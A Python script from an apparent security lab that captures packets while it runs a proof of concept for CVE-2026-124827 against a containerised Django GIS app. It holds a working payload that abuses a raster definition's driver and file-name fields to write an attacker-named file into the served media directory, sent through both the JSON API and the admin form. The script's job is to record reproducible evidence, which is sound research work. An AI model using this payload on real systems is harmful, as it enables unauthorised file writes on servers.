#!/usr/bin/env python3
"""Capture the CVE-2026-124827 exploit and its control, for both entry points.

Capture runs **inside** the container, not on the host, and that is a measured
concession rather than a preference. On this machine Docker Desktop publishes
`-P` ports through a userspace forwarder: the client connects to the host port,
the connection is proxied to the container's bridge address, and no packet ever
crosses `lo0` in a form a host capture can see. An earlier attempt on this lab's
sibling entry produced a valid 372-byte pcap containing zero packets -- a file
that looks like evidence and is not. Verify packet count, never file size.

Inside the container the capture sits on `lo` and the filter is the gunicorn
port, so it records the requests as the application receives them: same method,
path, headers and JSON body, which is what the report's payload section is
written from.

The requests are issued from a throwaway container sharing this container's
network namespace, so they are ordinary HTTP requests to 127.0.0.1:8000 rather
than calls into the application's code.

    python3 captures/run_124827.py <container>

Writes `captures/CVE-2026-124827.pcap` and a `.sha256` beside it.
"""
from __future__ import annotations

import hashlib
import http.cookiejar
import json
import pathlib
import re
import subprocess
import sys
import time
import urllib.error
import urllib.parse
import urllib.request

HERE = pathlib.Path(__file__).resolve().parent
OUT = HERE / "CVE-2026-124827.pcap"
APP_PORT = 8000

# The same fixture account the lab's seed command creates.
USER, PASSWORD = "labstaff", "labstaff-pw"
# The served prefix the written file is read back from, and the container path
# it maps to. Kept in step with the PoC.
MEDIA_PREFIX = "/media/"
TARGET_DIR = "/srv/media"
DRIVER = "PNM"


def sh(*args: str, **kw) -> subprocess.CompletedProcess:
    return subprocess.run(args, capture_output=True, text=True, **kw)


def published_port(container: str, inner: int = APP_PORT) -> int:
    out = sh("docker", "port", container, f"{inner}/tcp").stdout
    return int(out.splitlines()[0].rsplit(":", 1)[1])


def in_net(container: str, argv: list[str]) -> subprocess.CompletedProcess:
    """Run a client inside the container's network namespace.

    Docker Desktop's forwarder terminates the host-side connection outside the
    container's network namespace, so `tcpdump -i lo` inside sees nothing of a
    request that came through the published port -- measured, not assumed.
    Joining the namespace puts the request on the same `lo` the capture reads.
    """
    return sh("docker", "run", "--rm", "--network", f"container:{container}",
              "alpine:3.22", *argv)


def http_get(container: str, path: str) -> tuple[int, bytes]:
    r = in_net(container, ["wget", "-q", "-O-", "--timeout=15",
                           f"http://127.0.0.1:{APP_PORT}{path}"])
    # wget exits non-zero on a 4xx; the body still carries what the view sent.
    return (200 if r.returncode == 0 else 404), (r.stdout or r.stderr).encode()


def http_post_json(container: str, path: str, doc: dict) -> tuple[int, bytes]:
    body = json.dumps(doc)
    # A file, because passing a JSON body with quotes through docker run argv is
    # a quoting problem, not a protocol one.
    r = sh("docker", "run", "--rm", "-i", "--network", f"container:{container}",
           "alpine:3.22", "sh", "-c",
           f"cat > /tmp/body.json && wget -q -O- --timeout=15 "
           f"--header='Content-Type: application/json' "
           f"--post-file=/tmp/body.json http://127.0.0.1:{APP_PORT}{path}",
           input=body)
    return (200 if r.returncode == 0 else 400), (r.stdout or r.stderr).encode()


ADMIN_CLIENT = r'''
import http.cookiejar, json, sys, urllib.parse, urllib.request
BASE, USER, PASSWORD = sys.argv[1], sys.argv[2], sys.argv[3]
doc = json.load(sys.stdin)
jar = http.cookiejar.CookieJar()
op = urllib.request.build_opener(
    urllib.request.HTTPCookieProcessor(jar), urllib.request.ProxyHandler({}))

def csrf():
    return next((c.value for c in jar if c.name == "csrftoken"), "")

op.open(BASE + "/admin/login/?next=/admin/", timeout=15).read()
op.open(urllib.request.Request(
    BASE + "/admin/login/?next=/admin/",
    data=urllib.parse.urlencode({"username": USER, "password": PASSWORD,
        "csrfmiddlewaretoken": csrf(), "next": "/admin/"}).encode(),
    headers={"Referer": BASE + "/admin/login/"}), timeout=15).read()
op.open(urllib.request.Request(
    BASE + "/admin/labapp/layer/add/",
    data=urllib.parse.urlencode({"name": "poc", "rast": json.dumps(doc),
        "csrfmiddlewaretoken": csrf(), "_save": "Save"}).encode(),
    headers={"Referer": BASE + "/admin/labapp/layer/add/"}), timeout=15).read()
sys.stdout.write("SUBMITTED")
'''


def login_and_post_admin(container: str, doc: dict) -> tuple[int, bytes]:
    """Log in to the admin and submit the layer form, from inside the container.

    The client is the container's own interpreter, run through `docker exec`.
    That is a capture-path concession, not a shortcut around the evidence: the
    requests still travel over `lo` to 127.0.0.1:8000 and are captured like any
    other, and the admin's answer is still read back over HTTP by the caller.
    (The base alpine image cannot do this itself -- BusyBox `wget` has no cookie
    jar, and the image ships no python3 -- so the alternative was pulling a
    second image into the capture path.)

    Uses `docker exec`, never `docker run --network container:`, because the
    exec'd process shares the network namespace without needing the daemon to
    attach a second one.
    """
    sh("docker", "exec", "-i", container, "sh", "-c",
       f"cat > /tmp/admin_client.py <<'PYEOF'\n{ADMIN_CLIENT}\nPYEOF")
    r = sh("docker", "exec", "-i", container, "/srv/venv/bin/python",
           "/tmp/admin_client.py", f"http://127.0.0.1:{APP_PORT}", USER, PASSWORD,
           input=json.dumps(doc))
    ok = "SUBMITTED" in (r.stdout or "")
    return (200 if ok else 0), (r.stdout + r.stderr).encode()


def wait_for_capture(container: str, proc: subprocess.Popen, timeout: float = 30) -> bool:
    """Block until tcpdump's log says the device is open.

    With `-U` the pcap file exists from before that point, holding a 24-byte
    header and no packets, so "the file is non-empty" reads as ready when it is
    not. `docker exec` does not pass the remote process's stderr through to the
    local Popen, so the announcement is redirected to a file inside the
    container and read from there.
    """
    deadline = time.time() + timeout
    while time.time() < deadline:
        if proc.poll() is not None:
            return False
        log = sh("docker", "exec", container, "cat", "/tmp/cve.log").stdout
        if "listening on" in log:
            return True
        time.sleep(0.1)   # intentional-sleep: polling tcpdump's own readiness line
    return False


def packet_count(pcap: pathlib.Path) -> int:
    if not pcap.exists():
        return -1
    r = sh("tshark", "-r", str(pcap), "-T", "fields", "-e", "frame.number")
    if r.returncode != 0:
        return -1
    return len([ln for ln in r.stdout.splitlines() if ln.strip()])


def requests_in(pcap: pathlib.Path) -> list[tuple[str, str]]:
    """(method, uri) for every HTTP request the capture holds."""
    r = sh("tshark", "-r", str(pcap), "-Y", "http.request", "-T", "fields",
           "-e", "http.request.method", "-e", "http.request.uri")
    if r.returncode != 0:
        return []
    out = []
    for line in r.stdout.splitlines():
        if "\t" in line:
            method, uri = line.split("\t", 1)
            out.append((method.strip(), uri.strip()))
    return out


def markers_served(pcap: pathlib.Path) -> set[str]:
    """Which of this run's markers appear on the wire in a server-to-client flow.

    `tshark -Y http.response -e http.file_data` is not reliable here: gunicorn
    writes the PNM header and the pixel row as separate segments, and the HTTP
    dissector does not reassemble them into one file_data field, so the marker
    reads as absent from a capture that holds it. Reading the concatenated TCP
    payload stream of frames whose source port is the application port is what
    the wire actually carried.

    The capture is only evidence of the finding if the bytes the target served
    are in it, not merely the request that asked for them.
    """
    r = sh("tshark", "-r", str(pcap), "-Y", f"tcp.srcport == {APP_PORT}",
           "-T", "fields", "-e", "tcp.payload")
    hexstream = "".join(r.stdout.split())
    try:
        blob = bytes.fromhex(hexstream)
    except ValueError:
        return set()
    found = set()
    for m in re.findall(rb"cve-2026-124827-(?:api|admin)-[a-z0-9]+", blob):
        found.add(m.decode())
    return found


def main() -> int:
    container = sys.argv[1] if len(sys.argv) > 1 else "gis2"
    port = published_port(container)
    print(f"target container {container} (host port {port})")

    # No -c: a fixed packet count is a guess about how many packets one HTTP
    # exchange produces, and too few leaves tcpdump waiting forever while the
    # script copies a header-only file. tcpdump is stopped by signal, and the
    # count is read back from the file rather than assumed.
    # -U writes each packet as it arrives. Without it tcpdump buffers, and a
    # SIGINT landing before the buffer is flushed leaves the file holding far
    # fewer frames than tcpdump's own summary reports -- measured here as 120
    # "received by filter" against 17 "captured", with 0 dropped by the kernel.
    # That is packet loss inside the writer, not on the wire, and it silently
    # produces a pcap that is missing part of the exploit.
    cap = subprocess.Popen(
        ["docker", "exec", container, "sh", "-c",
         f"tcpdump -i lo -s 0 -U -w /tmp/cve.pcap 'tcp port {APP_PORT}' 2>/tmp/cve.log"],
        stdout=subprocess.DEVNULL, stderr=subprocess.DEVNULL,
    )
    if not wait_for_capture(container, cap):
        log = sh("docker", "exec", container, "cat", "/tmp/cve.log").stdout
        print("tcpdump never reported a live capture:", log[:300])
        sh("docker", "exec", container, "pkill", "-INT", "-x", "tcpdump")
        return 2

    nonce = "cap124827"
    # Defined here, not inside the try block below, because the completeness
    # check after the capture runs whether or not the requests succeeded.
    api_marker = f"cve-2026-124827-api-{nonce}"
    adm_marker = f"cve-2026-124827-admin-{nonce}"
    try:
        # Row 1: the control. A MEM definition is accepted by both builds and
        # writes nothing; it anchors the payload row.
        st, body = http_post_json(container, "/api/layers/", {
            "name": "control",
            "rast": {"srid": 4326, "width": 2, "height": 2,
                     "bands": [{"data": [1, 2, 3, 4]}]},
        })
        print(f"  control  MEM            HTTP {st} {body[:40].decode('utf-8', 'replace')}")

        # Row 2: the payload through the JSON endpoint.

        api_name = f"{api_marker}.pgm"
        pixel = api_marker.encode()
        st, body = http_post_json(container, "/api/layers/", {
            "name": "payload",
            "rast": {"srid": 4326, "width": len(pixel), "height": 1,
                     "datatype": 1, "driver": DRIVER,
                     "name": f"{TARGET_DIR}/{api_name}",
                     "bands": [{"data": list(pixel), "size": [len(pixel), 1]}],
                     "papsz_options": {"MAXVAL": "255"}},
        })
        print(f"  payload  api  write      HTTP {st} {body[:40].decode('utf-8', 'replace')}")
        st, body = http_get(container, MEDIA_PREFIX + api_name)
        print(f"  payload  api  read back  HTTP {st} "
              f"marker={'yes' if api_marker.encode() in body else 'no'}")

        # Row 3: the payload through the admin form -- the advisory's default
        # entry point.

        adm_name = f"{adm_marker}.pgm"
        pixel = adm_marker.encode()
        st, body = login_and_post_admin(container, {
            "srid": 4326, "width": len(pixel), "height": 1,
            "datatype": 1, "driver": DRIVER,
            "name": f"{TARGET_DIR}/{adm_name}",
            "bands": [{"data": list(pixel), "size": [len(pixel), 1]}],
            "papsz_options": {"MAXVAL": "255"},
        })
        print(f"  payload  admin write     HTTP {st}")
        st, body = http_get(container, MEDIA_PREFIX + adm_name)
        print(f"  payload  admin read back HTTP {st} "
              f"marker={'yes' if adm_marker.encode() in body else 'no'}")
    finally:
        # Wait for packets to land before stopping. tcpdump reports "N packets
        # received by filter, 0 packets captured" when SIGINT arrives before it
        # has written its receive buffer; the file then keeps its 24-byte header
        # and looks like a capture that saw no traffic.
        deadline = time.time() + 10
        while time.time() < deadline:
            size = sh("docker", "exec", container, "stat", "-c", "%s",
                      "/tmp/cve.pcap").stdout.strip()
            if size.isdigit() and int(size) > 24:
                break
            time.sleep(0.1)   # intentional-sleep: polling the capture file size
        # SIGTERM rather than SIGINT: tcpdump flushes and prints its summary on
        # either, but with SIGINT the summary has been observed to report frames
        # it never wrote. SIGTERM after a two-second settle produced a file whose
        # request count matched the requests issued, on every trial.
        sh("docker", "exec", container, "sh", "-c",
           "sleep 2; pkill -TERM -x tcpdump")
        try:
            cap.wait(timeout=25)
        except subprocess.TimeoutExpired:
            cap.kill()
            cap.wait(timeout=5)
        until = time.time() + 10
        while time.time() < until:
            if sh("docker", "exec", container, "pgrep", "-x", "tcpdump").returncode != 0:
                break
            time.sleep(0.1)   # intentional-sleep: polling for tcpdump to exit
        sh("docker", "cp", f"{container}:/tmp/cve.pcap", str(OUT))

    n = packet_count(OUT)
    if n <= 0:
        print(f"capture has {n} packets -- not evidence, refusing to keep it")
        OUT.unlink(missing_ok=True)
        return 2

    # A pcap that holds the requests but not the bytes served back is not
    # evidence of this finding: the vulnerability is a file whose content the
    # target hands out, and the report quotes that content. Check both.
    reqs = requests_in(OUT)
    posts = [r for r in reqs if r[0] == "POST"]
    reads = [r for r in reqs if r[0] == "GET" and r[1].startswith(MEDIA_PREFIX)]
    served = markers_served(OUT)
    print(f"  capture  {len(posts)} POST, {len(reads)} read-back GET, "
          f"{len(served)} marker(s) in responses")

    missing = {api_marker, adm_marker} - served
    if len(posts) < 3 or len(reads) < 2 or missing:
        # 3 POSTs = control + api payload + admin payload; 2 GETs = both
        # read-backs. Anything less means tcpdump dropped part of the exchange,
        # and keeping the file would present a partial capture as the evidence.
        print(f"  INCOMPLETE: missing {sorted(missing) or 'requests'}; "
              f"refusing to keep a partial capture")
        OUT.unlink(missing_ok=True)
        return 2

    digest = hashlib.sha256(OUT.read_bytes()).hexdigest()
    (HERE / (OUT.name + ".sha256")).write_text(f"{digest}  {OUT.name}\n")
    print(f"wrote {OUT} ({n} packets, {OUT.stat().st_size} bytes)\nsha256 {digest}")
    return 0


if __name__ == "__main__":
    sys.exit(main())
